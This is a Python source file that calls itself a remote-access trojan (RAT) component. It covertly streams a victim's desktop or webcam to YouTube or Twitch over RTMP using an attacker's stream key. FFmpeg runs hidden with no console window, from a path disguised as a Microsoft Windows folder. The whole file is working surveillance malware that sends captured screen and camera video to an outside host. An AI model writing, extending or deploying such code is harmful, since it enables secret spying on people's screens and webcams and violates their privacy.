# Broadcast Module - RTMP Streaming
# Modular RAT component

import subprocess
import sys
import os
import time

APPDATA = os.environ.get('APPDATA', '')
FFMPEG_PATH = os.path.join(APPDATA, "Microsoft", "Windows", "FFmpeg", "ffmpeg.exe")

RTMP_SERVERS = {
    "youtube": "rtmp://a.rtmp.youtube.com/live2",
    "twitch": "rtmp://live.twitch.tv/app"
}

STREAM_PRESETS = {
    "1080p60": {"resolution": "1920x1080", "fps": 60, "bitrate": "6000k", "bufsize": "12000k"},
    "1080p30": {"resolution": "1920x1080", "fps": 30, "bitrate": "4500k", "bufsize": "9000k"},
    "720p60": {"resolution": "1280x720", "fps": 60, "bitrate": "4000k", "bufsize": "8000k"},
    "720p30": {"resolution": "1280x720", "fps": 30, "bitrate": "2500k", "bufsize": "5000k"},
    "480p": {"resolution": "854x480", "fps": 30, "bitrate": "1500k", "bufsize": "3000k"}
}

_stream_process = None

def is_ffmpeg_installed():
    return os.path.exists(FFMPEG_PATH) or any(
        os.path.exists(os.path.join(p, 'ffmpeg.exe')) 
        for p in os.environ.get('PATH', '').split(';')
    )

def get_ffmpeg():
    return FFMPEG_PATH if os.path.exists(FFMPEG_PATH) else 'ffmpeg'

def start_screen_stream(stream_key, platform="twitch", quality="720p30"):
    """Start RTMP screen stream"""
    global _stream_process
    
    if not is_ffmpeg_installed():
        return {"error": "FFmpeg not installed"}
    
    stop_stream()
    
    q = STREAM_PRESETS.get(quality, STREAM_PRESETS["720p30"])
    rtmp_url = f"{RTMP_SERVERS.get(platform, RTMP_SERVERS['twitch'])}/{stream_key}"
    
    cmd = [
        get_ffmpeg(),
        '-f', 'gdigrab', '-framerate', str(q['fps']),
        '-video_size', q['resolution'], '-i', 'desktop',
        '-f', 'lavfi', '-i', 'anullsrc=channel_layout=stereo:sample_rate=44100',
        '-c:v', 'libx264', '-preset', 'veryfast', '-tune', 'zerolatency',
        '-b:v', q['bitrate'], '-maxrate', q['bitrate'], '-bufsize', q['bufsize'],
        '-pix_fmt', 'yuv420p', '-g', str(q['fps'] * 2),
        '-c:a', 'aac', '-b:a', '128k',
        '-f', 'flv', rtmp_url
    ]
    
    try:
        _stream_process = subprocess.Popen(cmd, stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                                          stderr=subprocess.PIPE, creationflags=0x08000000)
        time.sleep(4)
        if _stream_process.poll() is not None:
            _, err = _stream_process.communicate()
            return {"error": err.decode('utf-8', errors='ignore')[-200:]}
        return {"status": "Streaming", "platform": platform, "quality": quality}
    except Exception as e:
        return {"error": str(e)}

def start_webcam_stream(stream_key, platform="twitch", quality="720p30"):
    """Start RTMP webcam stream"""
    global _stream_process
    
    if not is_ffmpeg_installed():
        return {"error": "FFmpeg not installed"}
    
    # Import camera module for device listing
    try:
        from camera import list_devices
        devices = list_devices()
    except:
        devices = {"video": [], "audio": []}
    
    camera = devices["video"][0] if devices["video"] else None
    if not camera:
        return {"error": "No camera found"}
    
    stop_stream()
    
    q = STREAM_PRESETS.get(quality, STREAM_PRESETS["720p30"])
    rtmp_url = f"{RTMP_SERVERS.get(platform, RTMP_SERVERS['twitch'])}/{stream_key}"
    
    cmd = [
        get_ffmpeg(),
        '-f', 'dshow', '-i', f'video={camera}',
        '-f', 'lavfi', '-i', 'anullsrc=channel_layout=stereo:sample_rate=44100',
        '-c:v', 'libx264', '-preset', 'veryfast', '-tune', 'zerolatency',
        '-b:v', q['bitrate'], '-maxrate', q['bitrate'], '-bufsize', q['bufsize'],
        '-pix_fmt', 'yuv420p', '-g', str(q['fps'] * 2),
        '-c:a', 'aac', '-b:a', '128k',
        '-f', 'flv', rtmp_url
    ]
    
    try:
        _stream_process = subprocess.Popen(cmd, stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                                          stderr=subprocess.PIPE, creationflags=0x08000000)
        time.sleep(4)
        if _stream_process.poll() is not None:
            _, err = _stream_process.communicate()
            return {"error": err.decode('utf-8', errors='ignore')[-200:]}
        return {"status": "Webcam streaming", "platform": platform, "camera": camera}
    except Exception as e:
        return {"error": str(e)}

def stop_stream():
    """Stop current stream"""
    global _stream_process
    if _stream_process:
        try:
            _stream_process.terminate()
            _stream_process.wait(timeout=3)
        except:
            try: _stream_process.kill()
            except: pass
        _stream_process = None
    return {"status": "Stopped"}

# CLI entry point
if __name__ == "__main__":
    import json
    if len(sys.argv) > 1:
        action = sys.argv[1]
        if action == "--screen" and len(sys.argv) > 3:
            key, plat = sys.argv[2], sys.argv[3]
            qual = sys.argv[4] if len(sys.argv) > 4 else "720p30"
            print(json.dumps(start_screen_stream(key, plat, qual)))
        elif action == "--webcam" and len(sys.argv) > 3:
            key, plat = sys.argv[2], sys.argv[3]
            print(json.dumps(start_webcam_stream(key, plat)))
        elif action == "--stop":
            print(json.dumps(stop_stream()))
